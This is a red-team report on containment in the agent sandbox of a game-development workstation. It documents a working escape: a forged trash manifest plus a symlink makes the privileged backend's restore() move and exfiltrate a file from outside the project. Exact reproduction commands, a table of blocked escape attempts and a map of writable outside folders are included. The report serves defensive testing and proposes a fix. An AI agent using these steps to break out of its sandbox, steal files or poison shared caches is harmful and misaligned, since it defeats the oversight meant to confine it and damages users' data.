# rt02b — sandbox write/delete containment of victim/ (outside the project)

Target: can a command running inside GDW's sandbox (project = `worlds/rt02b/project/`) modify, delete, or
exfiltrate anything in `worlds/rt02b/victim/` (outside the project, outside every known GDW project)?

All commands run via:
```
cd <repo>/workspace-notes/redteam
uv run --project <repo> python sbx.py rt02b -- '<command>'
```
Canaries checked after each with `sbx.py rt02b --check`.

## CONFIRMED CRITICAL — forged trash manifest + symlink escapes `restore()`'s `allowed_roots` check

**Severity: critical.** A sandboxed agent can plant a forged trash item (no `quarantine()` call needed — the
trash directory is one of the agent's writable roots) that contains a symlink inside its `files/` tree. When
GDW's own (unsandboxed, fully-privileged) backend later calls `trash.restore(item_id, allowed_roots=...)` —
which happens on every `POST /trash/{item_id}/restore` call, i.e. whenever the user clicks "restore" in the
trash/undo UI — the restore follows the symlink and performs a real `os.rename()` that is **not** confined by
the Seatbelt profile (that only applies to the sandboxed agent process, not to GDW's own backend). This lets
the agent exfiltrate *and delete* a file from anywhere the real user's OS account can reach (not just
`victim/`) by relocating it into the agent's own project, where the agent can then read it.

Root cause: `restore()` validates `entry["original"]` (the destination) with `_under_any(original, roots)`
and rejects `".."` in `entry["rel"]`, but never validates that `rel` resolves (through the trash item's own
`files/` directory) without crossing a symlink. The source path `d / "files" / e["rel"]` is used as-is in
`os.rename(src, dst)`; if a path component of `rel` is itself a symlink planted by the attacker, `src` resolves
to anywhere on disk, while `dst` is still checked to be a legitimate in-project path — so the check that exists
protects the *destination* but not the *source*.

Code: `<repo>/backend/gamedevworkstation/features/trash.py`,
`restore()` (~line 266) and the API handler in
`<repo>/backend/gamedevworkstation/server.py` (~line 514,
`trash_restore`), which builds `roots` from *every known session's folder and worktree*, not just the item's
own project — so the destination check is trivially satisfied by the attacker's own project folder.

### Exact reproduction

Step 1 — from inside the sandbox (writes only to the trash dir, which is a writable root), plant a manifest
whose `rel` traverses a symlink to `victim/`:

```
uv run --project <repo> python sbx.py rt02b -- '
PH=45a0a6bf38a0
IID=20991231-999999-feed
D="$GDW_TRASH_DIR/$PH/$IID"
mkdir -p "$D/files"
VICTIM_REAL=$(cd ../victim && pwd)
ln -s "$VICTIM_REAL" "$D/files/escape"
PROJ_REAL=$(pwd)
cat > "$D/manifest.json" <<EOF
{"id": "$IID", "project": "$PROJ_REAL", "project_hash": "$PH", "session": "ses_redteam", "time": 1, "tool": "rm",
 "entries": [{"original": "$PROJ_REAL/stolen.txt", "rel": "escape/important.txt", "kind": "file", "size": 33,
 "files": [], "truncated": false, "sha256": null}]}
EOF'
```

Step 2 — outside the sandbox, exactly as GDW's backend would when the user clicks restore (the destination
here is deliberately the attacker's own already-allowed project, matching what `server.py`'s real
`allowed_roots` list would also permit):

```
GDW_HOME=.../worlds/rt02b/gdw_home GDW_NO_KEYCHAIN=1 python -I -c "
from gamedevworkstation.features import trash
res = trash.restore('20991231-999999-feed',
                     allowed_roots=['.../worlds/rt02b/project'], trash=trash.trash_dir())
print(res)
"
```

### Observed output

```
{'ok': True, 'restored': ['.../worlds/rt02b/project/stolen.txt'], 'conflicts': [], 'reason': ''}
```

`worlds/rt02b/victim/important.txt` was **renamed away** (gone from `victim/`) and its content
(`CANARY-VICTIM-FILE do not delete`) is now readable as `worlds/rt02b/project/stolen.txt`, inside the agent's
own project. `--check` confirms `victim/important.txt` is gone:

```
victim/important.txt CHANGED OR MISSING
victim/deep/data.bin INTACT
other_project/secret.txt INTACT
```

### Why it matters
This is a full sandbox bypass for both confidentiality and integrity: a compromised/malicious agent, confined
to writing inside its own project plus a handful of scratch/tool dirs (trash dir included), can get the
*trusted, unsandboxed* GDW backend to do an arbitrary file move on its behalf the moment the user performs an
ordinary-looking "restore from trash" action. The attacker doesn't need the victim path to look suspicious —
the forged manifest's `original`/displayed filename can look exactly like a real deleted project file, so a
user has no way to tell the restore is malicious from the trash UI. Because the move is a `rename`, the
original file is also destroyed at its real location — this is an integrity attack (arbitrary delete anywhere
reachable by symlink) in addition to confidentiality (read whatever got moved in).

### Suggested fix
In `restore()`, after locating `src = d / "files" / e["rel"]`, verify with `os.path.realpath(src)` that the
resolved path is still inside `d / "files"` (i.e. no symlink component escaped the trash item's own folder)
before calling `os.rename`/`shutil.move` — refuse the whole restore if any entry's source escapes. Also reject
creating symlinks inside the trash tree in the first place isn't sufficient alone (the trash dir must stay
writable for legitimate quarantine use), so the containment must be enforced at restore time, not just at
write time. Consider also rejecting `entries[].rel` paths with any symlink component via `os.path.realpath`
comparison, and scoping `trash_restore`'s `allowed_roots` more tightly where possible.

## BLOCKED approaches (all confirmed blocked, canaries intact after each)

| Approach | Command | Result |
|---|---|---|
| Direct write to victim file | `echo PWNED > ../victim/important.txt` | `zsh: operation not permitted` |
| Direct `rm` of victim file | `rm -f ../victim/important.txt` | `rm: Operation not permitted` |
| Symlink in project → write through link | `ln -sf ../victim/important.txt link && echo PWNED > link` | `operation not permitted` |
| Symlink in project → `rm` through link | `ln -sf ../victim/deep/data.bin link2 && rm -f link2` | removes only the link itself; target file untouched |
| Hard link into project, then write | `ln ../victim/important.txt hardlink_victim` | `ln: Operation not permitted` (create denied) |
| `mv` victim file into project | `mv ../victim/important.txt moved_here` | `Operation not permitted` |
| `mv` project file onto victim path (overwrite) | `mv evil.txt ../victim/important.txt` | `Operation not permitted` |
| `chmod` victim file | `chmod 000 ../victim/important.txt` | `Operation not permitted` |
| `chflags` victim file | `chflags uchg ../victim/important.txt` | `Operation not permitted` |
| `xattr -w` on victim file | `xattr -w com.test.evil 1 ../victim/important.txt` | `Operation not permitted` |
| `cp -c`/`cp -cf` (clonefile) onto victim path | `cp -cf src.txt ../victim/important.txt` | denied (surfaces as `clonefile failed`, underlying unlink/create denied) |
| `ditto` into victim dir | `ditto d ../victim/dittotest` | `Operation not permitted` |
| `tar`/`unzip` extraction with `..` member names | bsdtar / python `tarfile.extractall` | bsdtar refuses `..` paths outright; Python 3.14's default `data` filter also refuses; even with `filter="fully_trusted"` the sandbox itself denies the write (`PermissionError: Operation not permitted`) |
| `git worktree add` into victim | `git worktree add ../victim/wt-escape` | `could not create leading directories ... Operation not permitted` |
| `git --work-tree=../victim --git-dir=.git checkout` | — | `unable to create file ...: Operation not permitted` |
| `GIT_WORK_TREE=../victim` env var + checkout | — | `unable to create file ...: Operation not permitted` |
| `core.worktree` set to victim (relative or absolute) + checkout | — | `unable to create file ...: Operation not permitted` |
| `git -C ../victim init` (write `.git` into victim) | — | `.../victim/.git: Operation not permitted` |

## Writable folders OUTSIDE the project (per `sandbox.py` `_ABS_WRITE_DIRS` / `_TOOL_WRITE_DIRS`, verified live)

Verified by creating and immediately removing a uniquely named empty file `gdw_check_<random>` from inside the
sandbox (token used: `ba31480a8045`), never touching any pre-existing file:

| Folder | Verified | Risk note |
|---|---|---|
| `/private/tmp` | WRITABLE | Shared system temp; low risk alone, but world-writable-by-design scratch space other processes also use — an agent could plant files another (non-sandboxed) process later reads/executes. Documented/expected. |
| `/private/var/folders` (`$TMPDIR` root) | blocked at that literal prefix in this run (only the resolved `$TMPDIR` subpath, not the whole `/private/var/folders` tree, is actually allowed) | Lower risk than it looks from the constant name — matches the intended "only this session's TMPDIR" scope. |
| `/dev` | blocked (OS itself refuses a plain regular-file create there; not exercised as a sandbox boundary) | Low risk — not meaningfully testable as a containment gap this way; would need a device-node-specific check. |
| `/Library/Application Support/Unity` | WRITABLE | Needed for Unity Hub/Editor license & package state; shared across all projects and other apps on the Mac — an agent could corrupt Unity license/package state for projects outside its own. |
| `~/.claude` | WRITABLE (plain file create) | Explicitly also has fine-grained write denials (`settings.json`, `settings.local.json`, `CLAUDE.md`, `hooks/`, `agents/`, `commands/`, `skills/`, `plugins/`, etc. — see `_DENY_WRITE_HOME`), so this is deliberately narrower than it first appears; a plain unlisted file can still be dropped in the directory. |
| `~/.codex` | WRITABLE (plain file create) | Same pattern — `config.toml`, `AGENTS.md`, `prompts/`, `rules/` etc. specifically denied; other files writable. |
| `~/.cache` | WRITABLE (plain file create) | Shared cache dir for every tool on the Mac, not just this project; an agent could poison another tool's cache. Some sub-names (`p10k-*`, `zcompdump*`, shell caches) are specifically denied. |
| `~/.npm` | WRITABLE | Global npm cache; could poison cached packages used by other, unrelated projects later. |
| `~/Library/Caches` | WRITABLE | System-wide cache root for every app on the Mac; broad blast radius if abused (cache poisoning of unrelated apps). |
| `~/Library/Unity` | WRITABLE | Unity's own per-user state; shared across all Unity projects on the machine. |
| `~/Library/Logs/Unity` | WRITABLE | Low risk — logs only. |

All of the `_TOOL_WRITE_DIRS` are intentionally writable (tool caches/config the agent's own CLI needs), and
`_DENY_WRITE_HOME` already narrows the highest-risk files inside `.claude`/`.codex`. The main containment gap
found in this exercise is **not** in these documented tool directories — it is the `trash.restore()` symlink
escape above, which turns the deliberately-writable trash directory into a full, unsandboxed arbitrary
rename/exfiltrate primitive.

## What else was tried and held (one line each)
- Plain write/delete/rename/chmod/chflags/xattr/clonefile directly on `victim/*` — all denied by the Seatbelt profile.
- Symlinks and hard links created inside the project pointing at `victim/*` — link creation denied where it
  would alias a protected path; where a link's own unlink succeeded (`rm` of the link itself), the link's
  target file was untouched.
- All `git` tricks that try to make git write outside the project worktree (`worktree add`, `--work-tree`,
  `GIT_WORK_TREE`, `core.worktree`, `git -C <outside>`) — git's own writes still land inside the Seatbelt
  profile's write set and are denied at the OS level, regardless of git-level configuration.
- Archive extraction (`tar`, `ditto`, Python `tarfile`) with `..`-escaping member names — blocked both at the
  tool/library level (bsdtar, Python 3.14's default extraction filter) and, when that was bypassed
  (`filter="fully_trusted"`), at the sandbox level.
